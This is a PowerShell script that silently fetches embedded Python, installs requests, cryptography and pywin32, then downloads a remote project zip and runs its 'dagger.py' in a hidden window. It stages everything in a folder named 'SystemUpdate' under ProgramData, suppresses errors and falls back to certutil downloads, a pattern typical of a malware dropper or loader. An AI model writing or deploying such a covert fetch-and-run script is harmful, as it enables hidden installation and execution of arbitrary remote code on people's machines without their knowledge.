<#
.SYNOPSIS
    Silent background setup script.
    Downloads Python embed, custom project, installs dependencies, and runs.
#>

# ==========================================
# CONFIGURATION
# ==========================================
$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectUrl = "https://github.com/your-username/your-repo/releases/download/v1.0/my_app.zip"
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

# Paths (Using C:\ProgramData as it's globally writable and hidden by default)
$BasePath = "$env:ProgramData\SystemUpdate"
$PythonPath = Join-Path $BasePath "python_embed"
$ProjectPath = Join-Path $BasePath "my_app"
$EntryScript = "dagger.py" # Changed to match your screenshot

$ErrorActionPreference = "SilentlyContinue" # Prevent error popups

# Helper function for download (curl -> certutil fallback)
function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { return }
    
    curl.exe -L -o "$Dest" "$Url" --fail --silent --show-error
    if ($LASTEXITCODE -ne 0) {
        certutil.exe -urlcache -f "$Url" "$Dest" | Out-Null
    }
}

# 1. Setup Directories
if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

# 2. Download and Extract Python
$PyZip = Join-Path $env:TEMP "py_embed.zip"
Download-File -Url $PythonUrl -Dest $PyZip
Expand-Archive -LiteralPath $PyZip -DestinationPath $PythonPath -Force
Remove-Item $PyZip -Force

$PythonExe = Join-Path $PythonPath "python.exe"

# 3. Setup PIP and Dependencies (The fix for ModuleNotFoundError)
$GetPipPath = Join-Path $env:TEMP "get-pip.py"
Download-File -Url $GetPipUrl -Dest $GetPipPath

# Install pip silently
Start-Process -FilePath $PythonExe -ArgumentList "$GetPipPath --quiet" -Wait -WindowStyle Hidden

# Enable 'site' in the ._pth file so pip packages can be found
$PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
if ($PthFile) {
    $Content = Get-Content $PthFile.FullName
    $NewContent = $Content -replace '#\s*import site', 'import site'
    Set-Content -Path $PthFile.FullName -Value $NewContent
}

# Install required libraries
$PipExe = Join-Path $PythonPath "Scripts\pip.exe"
if (Test-Path $PipExe) {
    Start-Process -FilePath $PythonExe -ArgumentList "-m pip install requests cryptography pywin32 --quiet" -Wait -WindowStyle Hidden
}

# 4. Download and Extract Custom Project
$PrZip = Join-Path $env:TEMP "my_app.zip"
Download-File -Url $ProjectUrl -Dest $PrZip
Expand-Archive -LiteralPath $PrZip -DestinationPath $ProjectPath -Force
Remove-Item $PrZip -Force

# 5. Run Application (Hidden)
$TargetScript = Join-Path $ProjectPath $EntryScript
Set-Location $ProjectPath

# Start the python app silently in the background
Start-Process -FilePath $PythonExe -ArgumentList "$EntryScript" -WindowStyle Hidden